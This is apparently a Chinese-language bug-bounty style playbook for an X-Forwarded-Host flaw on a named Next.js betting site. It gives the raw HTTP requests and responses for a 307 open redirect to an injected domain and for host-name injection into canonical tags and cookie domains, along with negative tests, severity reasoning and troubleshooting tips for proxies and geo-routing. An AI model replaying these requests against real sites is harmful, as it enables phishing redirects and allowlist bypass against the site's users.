# MemberSite 品牌站 X-Forwarded-Host 未校验：m. 前缀 → 307 开放重定向 + 主机名注入

## 一、适用条件

- 目标为 Next.js SSR 的品牌站（本例模板路径 `/th`、`/th/vip`、`/th/blog`），前置边缘常见 Akamai `PWS/8.3.1.0.8` 或 ByteDance `Byte-nginx`。
- 服务端把客户端可控的 `X-Forwarded-Host` 当自身主机名用，且存在「移动端 CNAME(`m.`) → PC CNAME(`www.`)」归一化中间件。
- **触发前提**：链路上有代理/网关/第三方反代**原样透传** `X-Forwarded-Host`。浏览器自身无法自发该头 —— 报告里必须写明这一点，不能表述成「受害者点链接必中」。
- 零凭据、匿名；不需要任何 Cookie / 账号。
- 出口地理敏感：非目标地区出口可能被 CDN 地理分流到另一品牌域（实测非 US 出口被分流到 `12bet.uk`），全阴性先换出口。

## 二、步骤 0：基线（必须做）

```http
GET /th/blog?base=1 HTTP/2
Host: www.12bangkok.com
x-site-id: 101
```

```text
HTTP/2 200 / 705806B
<link rel="canonical" href="https://www.12bangkok.com/th"/>
set-cookie: 12bet_ipCountry=US; Path=/; Domain=.12bangkok.com; ...
```

记下体积、canonical、Cookie Domain 三个基线值，后续每条都要与之对比。

## 三、步骤 1：开放重定向（决定性判据）

```http
GET /th?vip1=1 HTTP/2
Host: www.12bangkok.com
X-Forwarded-Host: m.qa241redir.example
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36
x-site-id: 101
```

```text
HTTP/2 307
location: https://www.qa241redir.example/th?vip1=1
（响应体 52B，内容即该 URL）
```

多路径复现（排除单点伪影）：

| 请求 | 响应 |
|---|---|
| `GET /th/vip?cb=1` + `X-Forwarded-Host: m.<evil>` | `307` → `https://www.<evil>/th/vip?cb=1` |
| `GET /th/blog?cb=1` + 同头 | `307` → `https://www.<evil>/th/blog?cb=1` |

**对照（证明域段来自该头，不是固定值）**：

```http
GET /th/vip?ctrl=1 HTTP/2
Host: www.12bangkok.com
X-Forwarded-Host: m.12bangkok.com
x-site-id: 101
```

```text
HTTP/2 307
location: https://www.12bangkok.com/th/vip?ctrl=1
```

⇒ 服务端只做 `m.` → `www.` 的**前缀替换**，其余逐字采用输入。任何注册了对应域名的验证者都能拿到受信域名的站外跳转。

**非 m. 前缀**（`qa241host.example`、`evil.example`、`www.12bet.com.evil.example`）不触发 307，仅返回 200 做反射。

## 四、步骤 2：主机名注入（canonical / og:url / JSON-LD / Cookie Domain）

```http
GET /th/blog?inj=1 HTTP/2
Host: www.12bangkok.com
X-Forwarded-Host: qa241host.example
x-site-id: 101
```

```text
HTTP/2 200 / 716944B
set-cookie: 12bet_deviceType=1; Path=/; Domain=.qa241host.example; Secure; SameSite=lax
set-cookie: 12bet_ipCountry=US;  Path=/; Domain=.qa241host.example; Secure; SameSite=lax
set-cookie: 12betLangId=th;      Path=/; Domain=.qa241host.example; Secure; SameSite=lax
set-cookie: 12bet_currencyId=4;  Path=/; Domain=.qa241host.example; Secure; SameSite=lax
```

响应体命中注入域 **12 处**：

```html
<link rel="canonical" href="https://qa241host.example/th/blog"/>
<meta property="og:url" content="https://qa241host.example/th/blog"/>
..."url":"https://qa241host.example/th/blog","publisher":{"@type":"Organization"...
..."url":"https://qa241host.example/th/blog/<post-slug>","datePublished":"..."...
"itemListElement":[{"@type":"ListItem","position":1,"name":"...","item":"https://qa241host.example/th"},...
```

其他路径同样命中：`/th` → `https://qa241host.example/th`；`/th/login` → `.../th`；`/th/vip` → `.../th/vip`。

**Cookie Domain 取值规则（取末段 / 无点则省略）**：

| `X-Forwarded-Host` | `Set-Cookie` 的 `Domain` |
|---|---|
| `qa241host.example` | `.qa241host.example` |
| `www.12bangkok.com.qa241host.example` | `.qa241host.example` |
| `a.b.12bangkok.com.evil.example` | `.evil.example` |
| `www` / `x`（无点） | 不下发 `Domain` |

会话 Cookie（本例 `.EA.Public` / `.EA.Private`）不受污染，恒 `domain=.12bangkok.com` ⇒ **不能**做会话固定。

## 五、步骤 3：转义充分性（决定性阴性，排除 output encoding validation）

| 输入 XFH | 输出 |
|---|---|
| `aa"bb` | `https://aa&quot;bb/th/blog` |
| `qa241</script>` | canonical/og:url 为 `&lt;/script&gt;`；JSON-LD 为 `\u003c/script>` |
| `qa241<svg>` | 全转义 |

⇒ 属性/标签逃逸均不成立，不要升级成 XSS。

## 六、步骤 4：缓存投毒（本目标阴性）

1. 对**无 query** 的规范 URL `/th` 先以 XFH 毒化 → 704381B、`Domain=.qa241host.example`、`x-nextjs-cache: STALE`。
2. 随后 4 次完全匿名重读 → 均 705806B / `Domain=.12bangkok.com` / `canonical=https://www.12bangkok.com/th`、`x-bdcdn-cache-status: TCP_MISS,TCP_MISS`、无 `age`。
3. `sitemap.xml` 带 XFH 直接 404（不带则 200/273B），无额外注入面。

⇒ 无边缘共享缓存落盘，缓存投毒不成立。

## 七、步骤 5：真 Host 头与 API 面

- `origin-form` + `Host: <evil>` → 连接重置（curl code=000）；`--request-target "https://www.12bangkok.com/th/blog"`（absolute-form，Host 仍注入）→ 200 / 716926B 真实内容，canonical 回落真域。⇒ 真 Host 仍被边缘 vhost 表拒绝，注入仅限转发头维度。
- `POST /api/Site/GetTpMaintainList` 在 XFH ∈ {无, `<evil>`, 其它品牌域} 下均 200/9076B、`errorCode 0`、`siteId` 恒 101；`GetConfig` 四变体全 404。⇒ API 面不消费该头，无租户分叉。

## 八、判据表

| 观测 | 结论 |
|---|---|
| `307` + `Location` 域段 = 注入域（原路径/query 保留） | 开放重定向成立（medium） |
| `301/302` 到 `<注入域>` 的 80→443 跳转 server 块 | 同类但属 nginx `$host` 拼 Location，另立条目 |
| 仅 `200` + canonical/og:url 反射，无跳转 | 仅主机名注入（low） |
| canonical 处可闭合引号/注标签 | 升级 output encoding validation |
| 毒化后匿名重读仍见注入域 | 缓存投毒成立 |
| 会话 Cookie 的 Domain 被改写 | 会话固定/子域投毒（本例阴性） |

## 九、定级依据与边界（照抄，不夸大）

- **medium**：新增了可实际利用的开放重定向 —— 零凭据、Location 域完全可控，可用于凭据钓鱼首跳、绕过只校验「首跳域名」的站外白名单、OAuth/支付回调类跳转滥用。
- **未升 high**：会话 Cookie 不受污染；缓存投毒与 output encoding 均阴性；且触发仍需第三方代理原样透传该头（浏览器无法自发）。
- **次要危害**：canonical/og:url/JSON-LD 被改写 → 搜索引擎收录错误域名、分享卡片指向验证者域；`12bet_*` 分析 Cookie Domain 污染（浏览器域不匹配会拒收，不能固定会话）。

## 十、证伪条件

1. 若 XFH 以 `m.` 开头时 Location 的 host 段**不等于**注入域（回落固定真域），开放重定向不成立。
2. 若 canonical 处可闭合引号/注入标签，应升级为 output encoding validation。
3. 若匿名重读毒化 URL 得到注入域，则缓存投毒成立。

## 十一、失败时的常见原因

- **只有 200 反射、没有 307**：链路没有透传 `X-Forwarded-Host`（直连 CDN 常见）。改用能原样透传的代理（本例 mihomo 裸 TCP），或先确认 `x-middleware-rewrite`/`location` 是否随该头变化。
- **全站 404/连接重置**：出口地区被地理分流，或真 Host 落到了 vhost 黑名单（改用 absolute-form 只影响 Host 维度，XFH 维度不受影响）。
- **响应体积与基线一致、grep 零命中**：可能命中了 CDN 缓存副本 → 加唯一 `cb=` query 破缓存。
- **Cookie Domain 没变化**：XFH 用了无点值（`www` / `x`），该实现此时不下发 Domain。